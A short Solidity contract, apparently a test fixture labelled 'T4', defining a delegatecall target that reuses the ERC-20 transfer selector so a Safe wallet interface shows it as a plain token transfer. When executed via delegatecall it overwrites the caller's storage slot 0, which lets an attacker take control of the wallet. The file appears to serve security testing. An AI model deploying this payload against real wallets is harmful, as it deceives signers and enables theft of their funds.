// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

/// Delegatecall target for T4. Its only function shares ERC-20 transfer's selector so a Safe
/// UI decodes it as `transfer(to, amount)`; run via delegatecall it overwrites the caller's slot 0.
contract SlotWriter {
    function transfer(address to, uint256) external {
        assembly {
            sstore(0, to)
        }
    }
}
